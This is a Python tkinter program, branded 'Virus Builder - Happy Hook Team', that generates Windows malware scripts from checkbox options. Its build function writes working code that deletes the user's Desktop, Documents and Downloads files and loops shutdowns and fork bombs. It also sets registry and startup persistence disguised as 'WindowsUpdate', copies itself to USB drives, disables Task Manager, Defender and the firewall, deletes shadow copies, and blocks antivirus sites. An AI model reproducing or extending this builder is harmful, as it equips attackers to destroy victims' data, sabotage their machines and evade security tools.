from tkinter import *
from tkinter import ttk
from tkinter import messagebox

def virus_builder():
    root = Tk()
    root.title("Virus Builder - Happy Hook Team")
    root.geometry("900x800")
    root.configure(bg="#1a1a1a")
    root.resizable(True, True)

    # Title
    title = Label(root, text="🦠 Virus Builder", font=("Arial", 20, "bold"), bg="#1a1a1a", fg="red")
    title.pack(pady=10)

    # Top Frame - Type + Name
    top_frame = Frame(root, bg="#1a1a1a")
    top_frame.pack(fill=X, padx=20)

    type_label = Label(top_frame, text="Virus Type:", font=("Arial", 11), bg="#1a1a1a", fg="white")
    type_label.grid(row=0, column=0, padx=10, sticky=W)

    virus_type = ttk.Combobox(top_frame, values=[
        "Fake Error", "Fork Bomb", "Screen Locker", "File Flooder",
        "Infinite Notepad", "Shutdown Loop", "CPU Burner", "RAM Flooder"
    ], state="readonly", width=25)
    virus_type.current(0)
    virus_type.grid(row=0, column=1, padx=10)

    name_label = Label(top_frame, text="Output Name:", font=("Arial", 11), bg="#1a1a1a", fg="white")
    name_label.grid(row=0, column=2, padx=10, sticky=W)

    name_entry = Entry(top_frame, width=20, bg="#2a2a2a", fg="white", insertbackground="white")
    name_entry.insert(0, "output")
    name_entry.grid(row=0, column=3, padx=10)

    icon_label = Label(top_frame, text="Fake Icon:", font=("Arial", 11), bg="#1a1a1a", fg="white")
    icon_label.grid(row=1, column=0, padx=10, pady=5, sticky=W)

    icon_type = ttk.Combobox(top_frame, values=[
        "None", "Notepad", "Chrome", "Word", "Excel", "Calculator", "Explorer"
    ], state="readonly", width=25)
    icon_type.current(0)
    icon_type.grid(row=1, column=1, padx=10)

    # ─── Scrollable Features Frame ───
    canvas_frame = Frame(root, bg="#1a1a1a")
    canvas_frame.pack(fill=BOTH, expand=True, padx=20, pady=5)

    canvas  = Canvas(canvas_frame, bg="#1a1a1a", highlightthickness=0)
    scrollbar = Scrollbar(canvas_frame, orient=VERTICAL, command=canvas.yview)
    scroll_frame = Frame(canvas, bg="#1a1a1a")

    scroll_frame.bind("<Configure>", lambda e: canvas.configure(scrollregion=canvas.bbox("all")))
    canvas.create_window((0, 0), window=scroll_frame, anchor="nw")
    canvas.configure(yscrollcommand=scrollbar.set)

    canvas.pack(side=LEFT, fill=BOTH, expand=True)
    scrollbar.pack(side=RIGHT, fill=Y)

    cb_vars = {}

    def make_section(parent, title, items, columns=3):
        frame = LabelFrame(parent, text=f" {title} ", font=("Arial", 10, "bold"),
                           bg="#1a1a1a", fg="cyan", bd=2, relief=GROOVE)
        frame.pack(fill=X, padx=10, pady=5)
        for i, (key, label) in enumerate(items):
            cb_vars[key] = BooleanVar()
            row = i // columns
            col = i %  columns
            Checkbutton(frame, text=label, variable=cb_vars[key],
                        bg="#1a1a1a", fg="white", selectcolor="#2a2a2a",
                        activebackground="#1a1a1a", activeforeground="cyan",
                        font=("Arial", 9)).grid(row=row, column=col, sticky=W, padx=15, pady=2)

    # ── SYSTEM DAMAGE ──
    make_section(scroll_frame, "💀 System Damage", [
        ("disable_taskmanager",  "🔒 Disable Task Manager"),
        ("disable_cmd",          "🔒 Disable CMD"),
        ("disable_regedit",      "🔒 Disable Regedit"),
        ("disable_control",      "🔒 Disable Control Panel"),
        ("disable_usb",          "🔌 Disable USB Ports"),
        ("disable_wifi",         "📡 Disable WiFi"),
        ("disable_mouse",        "🖱️ Disable Mouse"),
        ("disable_keyboard",     "⌨️ Disable Keyboard"),
        ("block_websites",       "🌐 Block Websites"),
        ("corrupt_mbr",          "💾 Corrupt MBR (Dangerous)"),
    ])

    # ── STARTUP & PERSISTENCE ──
    make_section(scroll_frame, "🔁 Startup & Persistence", [
        ("startup",              "🔁 Add to Startup"),
        ("hide_file",            "👻 Hide Output File"),
        ("copy_system32",        "📁 Copy to System32"),
        ("registry_persist",     "🗂️ Registry Persistence"),
        ("task_scheduler",       "⏰ Add to Task Scheduler"),
        ("copy_usb",             "💾 Spread to USB Drives"),
    ])

    # ── ANNOYANCE ──
    make_section(scroll_frame, "😈 Annoyance", [
        ("fake_bsod",            "💀 Fake BSOD Popup"),
        ("spam_popups",          "📢 Spam 100 Popups"),
        ("flip_screen",          "🔄 Flip Screen Upside Down"),
        ("change_wallpaper",     "🖼️ Change Wallpaper to Black"),
        ("mute_volume",          "🔇 Mute System Volume"),
        ("max_volume",           "🔊 Set Volume to MAX"),
        ("swap_mouse_buttons",   "🖱️ Swap Mouse Buttons"),
        ("move_mouse",           "🖱️ Move Mouse Randomly"),
        ("open_cdrom",           "💿 Open CD-ROM Loop"),
        ("invert_colors",        "🎨 Invert Screen Colors"),
        ("shake_windows",        "🪟 Shake All Windows"),
        ("infinite_notepad",     "📝 Spam Open Notepad"),
    ])

    # ── FILE SYSTEM ──
    make_section(scroll_frame, "🗂️ File System", [
        ("delete_desktop",       "🗑️ Delete Desktop Files"),
        ("delete_documents",     "🗑️ Delete Documents"),
        ("delete_downloads",     "🗑️ Delete Downloads"),
        ("encrypt_files",        "🔐 Encrypt Files (.hhenc)"),
        ("rename_files",         "✏️ Rename All Files to Junk"),
        ("fill_disk",            "💽 Fill Disk with Junk Files"),
        ("scramble_extensions",  "🔀 Scramble File Extensions"),
    ])

    # ── NETWORK ──
    make_section(scroll_frame, "🌐 Network", [
        ("flood_network",        "🌊 Network Packet Flood"),
        ("change_dns",           "🌐 Change DNS to Junk"),
        ("block_discord",        "🚫 Block Discord"),
        ("block_steam",          "🚫 Block Steam"),
        ("block_antivirus",      "🚫 Block Antivirus Sites"),
    ])

    # ── PERFORMANCE ──
    make_section(scroll_frame, "🔥 Performance", [
        ("cpu_burner",           "🔥 Burn CPU (100%)"),
        ("ram_flooder",          "💾 Flood RAM"),
        ("fork_bomb",            "💣 Fork Bomb"),
        ("crash_explorer",       "💥 Crash Windows Explorer"),
        ("shutdown_loop",        "🔄 Shutdown Loop"),
        ("bsod_trigger",         "💀 Trigger Real BSOD"),
    ])

    # ── STEALTH ──
    make_section(scroll_frame, "🕵️ Stealth", [
        ("fake_name",            "🎭 Fake Process Name"),
        ("anti_vm",              "🖥️ Anti Virtual Machine"),
        ("anti_debug",           "🐛 Anti Debugging"),
        ("delete_shadow",        "🗑️ Delete Shadow Copies"),
        ("disable_defender",     "🛡️ Disable Windows Defender"),
        ("disable_firewall",     "🔥 Disable Firewall"),
    ])

    # ── FUN ──
    make_section(scroll_frame, "😂 Fun", [
        ("open_youtube",         "▶️ Open Random YouTube Video"),
        ("open_jumpscare",       "😱 Open Jumpscare"),
        ("rickroll",             "🎵 Open Rickroll"),
        ("change_desktop_icons", "🖼️ Scramble Desktop Icons"),
        ("matrix_screen",        "💻 Show Matrix Screen"),
        ("speak_text",           "🔊 Speak Random Text"),
    ])

    # Status
    status_label = Label(root, text="", font=("Arial", 10), bg="#1a1a1a", fg="lime")
    status_label.pack(pady=3)

    def build():
        vtype = virus_type.get()
        fname = name_entry.get().strip()

        if not fname:
            status_label.config(text="[❌] Enter a file name.", fg="red")
            return

        code = "import os, sys, subprocess, ctypes, shutil, glob, threading, time, random\n\n"

        # Base virus
        if vtype == "Fake Error":
            code += 'ctypes.windll.user32.MessageBoxW(0, "A critical error has occurred.", "System Error", 0x10)\n'
        elif vtype == "Fork Bomb":
            code += 'while True:\n    os.system(f"start python {sys.argv[0]}")\n'
        elif vtype == "Screen Locker":
            code += ('import tkinter as tk\nroot=tk.Tk()\nroot.attributes("-fullscreen",True)\n'
                     'root.attributes("-topmost",True)\ntk.Label(root,text="LOCKED",font=("Arial",80),'
                     'fg="red",bg="black").pack(expand=True)\nroot.mainloop()\n')
        elif vtype == "File Flooder":
            code += 'for i in range(10000):\n    open(f"file_{i}.txt","w").write("flood")\n'
        elif vtype == "Infinite Notepad":
            code += 'while True:\n    os.system("notepad.exe")\n    time.sleep(0.3)\n'
        elif vtype == "Shutdown Loop":
            code += 'while True:\n    os.system("shutdown /s /t 1")\n'
        elif vtype == "CPU Burner":
            code += 'def burn():\n    while True: pass\nfor _ in range(64):\n    threading.Thread(target=burn,daemon=True).start()\ntime.sleep(99999)\n'
        elif vtype == "RAM Flooder":
            code += 'data=[]\nwhile True:\n    data.append("x"*10**6)\n'

        # System Damage
        if cb_vars.get("disable_taskmanager").get():
            code += '\nsubprocess.run(["reg","add",r"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System","/v","DisableTaskMgr","/t","REG_DWORD","/d","1","/f"])\n'
        if cb_vars.get("disable_cmd").get():
            code += '\nsubprocess.run(["reg","add",r"HKCU\\Software\\Policies\\Microsoft\\Windows\\System","/v","DisableCMD","/t","REG_DWORD","/d","1","/f"])\n'
        if cb_vars.get("disable_regedit").get():
            code += '\nsubprocess.run(["reg","add",r"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System","/v","DisableRegistryTools","/t","REG_DWORD","/d","1","/f"])\n'
        if cb_vars.get("disable_wifi").get():
            code += '\nsubprocess.run(["netsh","interface","set","interface","Wi-Fi","disable"])\n'
        if cb_vars.get("disable_mouse").get():
            code += '\nsubprocess.run(["reg","add",r"HKCU\\Control Panel\\Mouse","/v","MouseSpeed","/t","REG_SZ","/d","0","/f"])\n'
        if cb_vars.get("block_websites").get():
            code += '\nhosts = r"C:\\Windows\\System32\\drivers\\etc\\hosts"\nsites = ["google.com","facebook.com","youtube.com","twitter.com"]\nwith open(hosts,"a") as f:\n    for s in sites: f.write(f"\\n127.0.0.1 {s}")\n'

        # Startup & Persistence
        if cb_vars.get("startup").get():
            code += f'\nshutil.copy(__file__, os.path.join(os.getenv("APPDATA"),r"Microsoft\\Windows\\Start Menu\\Programs\\Startup\\{fname}.py"))\n'
        if cb_vars.get("hide_file").get():
            code += '\nsubprocess.run(["attrib","+h","+s",__file__])\n'
        if cb_vars.get("registry_persist").get():
            code += f'\nsubprocess.run(["reg","add",r"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run","/v","WindowsUpdate","/t","REG_SZ","/d",sys.argv[0],"/f"])\n'
        if cb_vars.get("copy_usb").get():
            code += '\nfor drive in "DEFGHIJKLMNOPQRSTUVWXYZ":\n    p=f"{drive}:\\\\"\n    if os.path.exists(p):\n        shutil.copy(__file__,p)\n'

        # Annoyance
        if cb_vars.get("fake_bsod").get():
            code += '\nctypes.windll.user32.MessageBoxW(0,"IRQL_NOT_LESS_OR_EQUAL\\n0x0000000A\\nWindows has shut down to prevent damage.","BSOD ERROR",0x10)\n'
        if cb_vars.get("spam_popups").get():
            code += '\nfor i in range(100):\n    threading.Thread(target=lambda:ctypes.windll.user32.MessageBoxW(0,"ERROR!","ERROR",0x10)).start()\n'
        if cb_vars.get("change_wallpaper").get():
            code += '\nctypes.windll.user32.SystemParametersInfoW(20,0,"",3)\n'
        if cb_vars.get("mute_volume").get():
            code += '\nsubprocess.run(["nircmd.exe","mutesysvolume","1"])\n'
        if cb_vars.get("max_volume").get():
            code += '\nsubprocess.run(["nircmd.exe","setsysvolume","65535"])\n'
        if cb_vars.get("swap_mouse_buttons").get():
            code += '\nctypes.windll.user32.SwapMouseButton(True)\n'
        if cb_vars.get("move_mouse").get():
            code += '\nimport ctypes\ndef jiggle():\n    while True:\n        ctypes.windll.user32.SetCursorPos(random.randint(0,1920),random.randint(0,1080))\n        time.sleep(0.1)\nthreading.Thread(target=jiggle,daemon=True).start()\n'
        if cb_vars.get("infinite_notepad").get():
            code += '\nfor _ in range(30):\n    subprocess.Popen(["notepad.exe"])\n'
        if cb_vars.get("open_cdrom").get():
            code += '\nwhile True:\n    ctypes.windll.WINMM.mciSendStringW("set cdaudio door open",None,0,None)\n    time.sleep(1)\n'

        # File System
        if cb_vars.get("delete_desktop").get():
            code += '\n[os.remove(f) for f in glob.glob(os.path.join(os.path.expanduser("~"),"Desktop","*")) if os.path.isfile(f)]\n'
        if cb_vars.get("delete_documents").get():
            code += '\n[os.remove(f) for f in glob.glob(os.path.join(os.path.expanduser("~"),"Documents","*")) if os.path.isfile(f)]\n'
        if cb_vars.get("delete_downloads").get():
            code += '\n[os.remove(f) for f in glob.glob(os.path.join(os.path.expanduser("~"),"Downloads","*")) if os.path.isfile(f)]\n'
        if cb_vars.get("fill_disk").get():
            code += '\nfor i in range(500):\n    with open(f"junk_{i}.bin","wb") as f:\n        f.write(os.urandom(10**7))\n'
        if cb_vars.get("rename_files").get():
            code += '\nfor f in glob.glob(os.path.join(os.path.expanduser("~"),"Desktop","*")):\n    try: os.rename(f,f+".junk")\n    except: pass\n'

        # Network
        if cb_vars.get("block_discord").get():
            code += '\nwith open(r"C:\\Windows\\System32\\drivers\\etc\\hosts","a") as f:\n    f.write("\\n127.0.0.1 discord.com\\n127.0.0.1 discordapp.com")\n'
        if cb_vars.get("block_antivirus").get():
            code += '\nwith open(r"C:\\Windows\\System32\\drivers\\etc\\hosts","a") as f:\n    f.write("\\n127.0.0.1 virustotal.com\\n127.0.0.1 malwarebytes.com\\n127.0.0.1 avast.com")\n'
        if cb_vars.get("change_dns").get():
            code += '\nsubprocess.run(["netsh","interface","ip","set","dns","Wi-Fi","static","0.0.0.0"])\n'

        # Performance
        if cb_vars.get("cpu_burner").get():
            code += '\ndef burn():\n    while True: pass\nfor _ in range(64):\n    threading.Thread(target=burn,daemon=True).start()\n'
        if cb_vars.get("ram_flooder").get():
            code += '\ndata=[]\nthreading.Thread(target=lambda:[data.append("x"*10**6) for _ in iter(int,1)],daemon=True).start()\n'
        if cb_vars.get("crash_explorer").get():
            code += '\nsubprocess.run(["taskkill","/f","/im","explorer.exe"])\n'
        if cb_vars.get("shutdown_loop").get():
            code += '\nos.system("shutdown /s /t 5")\n'

        # Stealth
        if cb_vars.get("anti_vm").get():
            code += '\nimport platform\nif any(x in platform.node().lower() for x in ["vmware","virtual","vbox"]):\n    sys.exit()\n'
        if cb_vars.get("anti_debug").get():
            code += '\nif ctypes.windll.kernel32.IsDebuggerPresent():\n    sys.exit()\n'
        if cb_vars.get("delete_shadow").get():
            code += '\nsubprocess.run(["vssadmin","delete","shadows","/all","/quiet"],shell=True)\n'
        if cb_vars.get("disable_defender").get():
            code += '\nsubprocess.run(["powershell","Set-MpPreference","-DisableRealtimeMonitoring","$true"],shell=True)\n'
        if cb_vars.get("disable_firewall").get():
            code += '\nsubprocess.run(["netsh","advfirewall","set","allprofiles","state","off"])\n'

        # Fun
        if cb_vars.get("rickroll").get():
            code += '\nimport webbrowser\nwebbrowser.open("https://www.youtube.com/watch?v=dQw4w9WgXcQ")\n'
        if cb_vars.get("open_youtube").get():
            code += '\nimport webbrowser\nvideos=["https://youtu.be/dQw4w9WgXcQ","https://youtu.be/9bZkp7q19f0"]\nwebbrowser.open(random.choice(videos))\n'
        if cb_vars.get("matrix_screen").get():
            code += '''
import tkinter as tk, random, threading, time
def matrix():
    win=tk.Tk()
    win.attributes("-fullscreen",True)
    win.configure(bg="black")
    win.attributes("-topmost",True)
    lbl=tk.Label(win,bg="black",fg="lime",font=("Courier",10),justify=LEFT)
    lbl.pack(expand=True)
    def update():
        while True:
            txt=""
            for _ in range(40):
                txt+="".join([chr(random.randint(33,126)) for _ in range(80)])+"\\n"
            lbl.config(text=txt)
            time.sleep(0.05)
    threading.Thread(target=update,daemon=True).start()
    win.mainloop()
threading.Thread(target=matrix,daemon=True).start()
'''
        if cb_vars.get("speak_text").get():
            code += '\nimport subprocess\nsubprocess.Popen(["powershell","-command","Add-Type -AssemblyName System.Speech;$s=New-Object System.Speech.Synthesis.SpeechSynthesizer;$s.Speak(\'Your computer has been hacked by Happy Hook Team\')"])\n'

        with open(f"{fname}.py", "w") as f:
            f.write(code)

        selected = sum(1 for v in cb_vars.values() if v.get())
        status_label.config(text=f"[✅] Built: {fname}.py with {selected} extra features!", fg="lime")
        messagebox.showinfo("Success", f"Built: {fname}.py\nExtra features: {selected}")

    # Buttons
    btn_frame = Frame(root, bg="#1a1a1a")
    btn_frame.pack(pady=5)

    Button(btn_frame, text="🔨 Build Virus", font=("Arial", 12, "bold"),
           bg="red", fg="white", width=18, command=build).grid(row=0, column=0, padx=10)

    Button(btn_frame, text="☑️ Select All", font=("Arial", 12, "bold"),
           bg="#333", fg="white", width=15,
           command=lambda: [v.set(True) for v in cb_vars.values()]).grid(row=0, column=1, padx=10)

    Button(btn_frame, text="🔲 Clear All", font=("Arial", 12, "bold"),
           bg="#333", fg="white", width=15,
           command=lambda: [v.set(False) for v in cb_vars.values()]).grid(row=0, column=2, padx=10)

    status_label = Label(root, text="", font=("Arial", 10), bg="#1a1a1a", fg="lime")
    status_label.pack(pady=3)

    Label(root, text="Made by Happy Hook Team | v0.0.1", font=("Arial", 8), bg="#1a1a1a", fg="gray").pack(side=BOTTOM, pady=5)

    root.mainloop()
